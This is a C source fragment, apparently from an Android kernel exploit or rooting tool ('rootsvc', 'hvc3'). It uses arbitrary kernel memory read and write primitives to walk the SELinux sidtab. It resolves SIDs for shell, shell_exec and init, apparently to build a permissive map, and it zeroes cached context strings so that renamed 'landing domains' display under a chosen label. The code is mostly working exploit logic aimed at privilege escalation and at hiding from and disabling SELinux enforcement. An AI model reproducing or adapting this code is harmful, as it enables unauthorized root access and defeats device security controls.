          "symtab size=%u bucket=%u@%016llx node=%016llx datum=%016llx\n",
          nprim, (unsigned long long)arr, (unsigned long long)tabva, renamed, st_size, bk,
          (unsigned long long)bktva, (unsigned long long)nodva,
          (unsigned long long)tdatum);
  if (rb != tv) {
    pr_warning("hvc3: ctx repoint verify mismatch\n");
    return;
  }
  /* sidtab_sid2str_get consults entry->cache (entry+0x50, DWARF) BEFORE
   * context_struct_to_string, so entries displayed pre-patch still return
   * the old string.  Zero the cache pointer of every entry whose type was
   * renamed: the next lookup recomputes through our array.  Safe: the old
   * cache block stays LRU-linked with parent->cache NULLed again on victim
   * eviction (sidtab_sid2str_put 0x108f73cc), no list corruption. */
  uint64_t sidtab = 0;
  memcpy(&sidtab, pdb + 0, 8); /* policy+0 = sidtab */
  int cleared = 0;
  if (sidtab && (sidtab >> 48) == 0xffffULL) {
    uint64_t roots[4] = {0};
    uintptr_t leaves[128];
    int n_leaves = 0;
    if (hvc_read_at(h, (uintptr_t)sidtab, roots, 32) == 0) {
      if (roots[1] && (roots[1] >> 48) == 0xffffULL) {
        static uint64_t ip[512];
        if (hvc_read_at(h, (uintptr_t)roots[1], ip, sizeof(ip)) == 0) {
          for (int i = 0; i < 512 && n_leaves < 128; i++) {
            if (ip[i] && (ip[i] >> 48) == 0xffffULL) {
              leaves[n_leaves++] = (uintptr_t)ip[i];
            }
          }
        }
      } else if (roots[0] && (roots[0] >> 48) == 0xffffULL) {
        leaves[n_leaves++] = (uintptr_t)roots[0];
      }
      unsigned char page[4096];
      uint64_t z = 0;
      for (int l = 0; l < n_leaves; l++) {
        if (hvc_read_at(h, leaves[l], page, sizeof(page)) != 0) {
          continue;
        }
        for (size_t off = 0; off + 0x68 <= sizeof(page); off += 0x68) {
          uint32_t esid = 0, etype = 0;
          memcpy(&esid, page + off, 4);
          memcpy(&etype, page + off + 0x10, 4);
          if (esid < 29 || esid > 20000) {
            continue;
          }
          for (int r = 0; r < nrt; r++) {
            if (rt[r] == etype) {
              if (hvc_write_at(h, leaves[l] + off + 0x50, &z, 8) == 0) {
                cleared++;
              }
              break;
            }
          }
        }
      }
    }
  }
  pr_success("hvc3: landing domains now display as \"u:r:%s:s0\" (caches cleared=%d)\n",
             name, cleared);
}

int scan_sidtab(int fd, struct resolved_sids *res) {
  memset(res, 0, sizeof(*res));

  /* Touch /system/bin/sh and toybox so erofs triggers inode_doinit and inserts shell_exec/toolbox_exec into sidtab */
  int sf = open("/system/bin/sh", O_RDONLY);
  if (sf >= 0)
    close(sf);
  int tb = open("/system/bin/toybox", O_RDONLY);
  if (tb >= 0)
    close(tb);

  uintptr_t state = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
  uint64_t policy = 0;
  if (configfs_read_once(fd, state + SELINUX_POLICY_OFF, &policy, 8) != 8 ||
      (policy >> 48) != 0xffffULL) {
    pr_warning("rootsvc: failed to read selinux_policy\n");
    return 0;
  }
  uint64_t sidtab = 0;
  if (configfs_read_once(fd, (uintptr_t)policy, &sidtab, 8) != 8 ||
      (sidtab >> 48) != 0xffffULL) {
    pr_warning("rootsvc: failed to read sidtab\n");
    return 0;
  }

  uint64_t roots[4] = {0};
  configfs_read_once(fd, (uintptr_t)sidtab, roots, sizeof(roots));
  pr_info("rootsvc: sidtab roots=%016llx %016llx %016llx %016llx\n",
          (unsigned long long)roots[0], (unsigned long long)roots[1],
          (unsigned long long)roots[2], (unsigned long long)roots[3]);

  /* Collect leaf page addresses */
  uintptr_t leaves[128];
  int n_leaves = 0;

  if (roots[1] && (roots[1] >> 48) == 0xffffULL) {
    /* Level 1 inner node: array of 512 pointers to leaf pages */
    uint64_t in_ptrs[512];
    ssize_t rd = configfs_read_once(fd, (uintptr_t)roots[1], in_ptrs, sizeof(in_ptrs));
    if (rd > 0) {
      int count = (int)(rd / 8);
      for (int i = 0; i < count && n_leaves < 128; i++) {
        if (in_ptrs[i] && (in_ptrs[i] >> 48) == 0xffffULL) {
          leaves[n_leaves++] = (uintptr_t)in_ptrs[i];
        }
      }
    }
  } else if (roots[0] && (roots[0] >> 48) == 0xffffULL) {
    leaves[n_leaves++] = (uintptr_t)roots[0];
  }

  pr_info("rootsvc: sidtab discovered %d leaf pages\n", n_leaves);

  /* Scan leaf pages */
  for (int l = 0; l < n_leaves; l++) {
    static unsigned char page[4096];
    /* ★ 16MB 块边界保护：configfs 原语以 (va & ~0xffffff) 为 page 基址、
     * (va & 0xffffff) 为块内偏移；若 offset+len 越过块尾，copy_to_user
     * 会读到块外（未映射/错误页）→ oops。截断到块尾。 */
    uintptr_t loff = leaves[l] & 0xffffffULL;
    size_t want = sizeof(page);
    if (loff + want > 0x1000000ULL) {
      want = (size_t)(0x1000000ULL - loff);
    }
    pr_info("rootsvc: sidtab leaf[%d] @ %016llx off=%#zx want=%zu\n", l,
            (unsigned long long)leaves[l], (size_t)loff, want);
    memset(page, 0, sizeof(page));
    ssize_t got = configfs_read_once(fd, leaves[l], page, want);
    pr_info("rootsvc: sidtab leaf[%d] read=%zd errno=%d\n", l, got, got < 0 ? errno : 0);
    if (got <= 0) {
      continue;
    }

    /* Detect stride: find distance between consecutive SIDs if possible, default 104 */
    size_t stride = 104;
    for (size_t off = 0; off + 208 <= sizeof(page); off += 8) {
      uint32_t s1 = 0, s2 = 0;
      memcpy(&s1, page + off, 4);
      memcpy(&s2, page + off + 104, 4);
      if (s1 >= 28 && s1 < 5000 && s2 == s1 + 1) {
        stride = 104;
        break;
      }
      memcpy(&s2, page + off + 96, 4);
      if (s1 >= 28 && s1 < 5000 && s2 == s1 + 1) {
        stride = 96;
        break;
      }
      memcpy(&s2, page + off + 112, 4);
      if (s1 >= 28 && s1 < 5000 && s2 == s1 + 1) {
        stride = 112;
        break;
      }
    }

    for (size_t off = 0; off + 20 <= sizeof(page); off += stride) {
      uint32_t sid = 0, type = 0;
      memcpy(&sid, page + off, 4);
      memcpy(&type, page + off + 16, 4);
      if (sid < 28 || sid > 10000) {
        continue;
      }
      if (sid == 73 && type) {
        res->init_type = type; /* u:r:init:s0 -> type ID for permissive_map */
      }
      switch (type) {
      case 235: /* block_device */
        if (!res->block_dev)
          res->block_dev = sid;
        break;
      case 449: /* tmpfs */
        if (!res->tmpfs)
          res->tmpfs = sid;
        break;
      case 475: /* system_file */
        if (!res->sys_file)
          res->sys_file = sid;
        break;
      case 498: /* vendor_file */
        if (!res->vendor_file)
          res->vendor_file = sid;
        break;
      case 526: /* system_data_root_file */
        if (!res->sys_data_root)
          res->sys_data_root = sid;
        break;
      case 527: /* system_data_file */
        if (!res->sys_data)
          res->sys_data = sid;
        break;
      case 550: /* shell_data_file */
        if (!res->shell_data)
          res->shell_data = sid;
        break;
      case 1386: /* shell */
        if (!res->shell)
          res->shell = sid;
        break;
      case 1387: /* shell_exec */
        if (!res->shell_exec)
          res->shell_exec = sid;
        break;
      case 1408: /* toolbox_exec */
        if (!res->toolbox_exec)
          res->toolbox_exec = sid;
        break;
      }
    }
  }

  pr_success("rootsvc: sidtab scan: shell=%u shell_exec=%u block=%u data_root=%u data=%u "
             "tmpfs=%u sys=%u vendor=%u\n",
             res->shell, res->shell_exec, res->block_dev, res->sys_data_root,
             res->sys_data, res->tmpfs, res->sys_file, res->vendor_file);
  return res->shell > 0;
}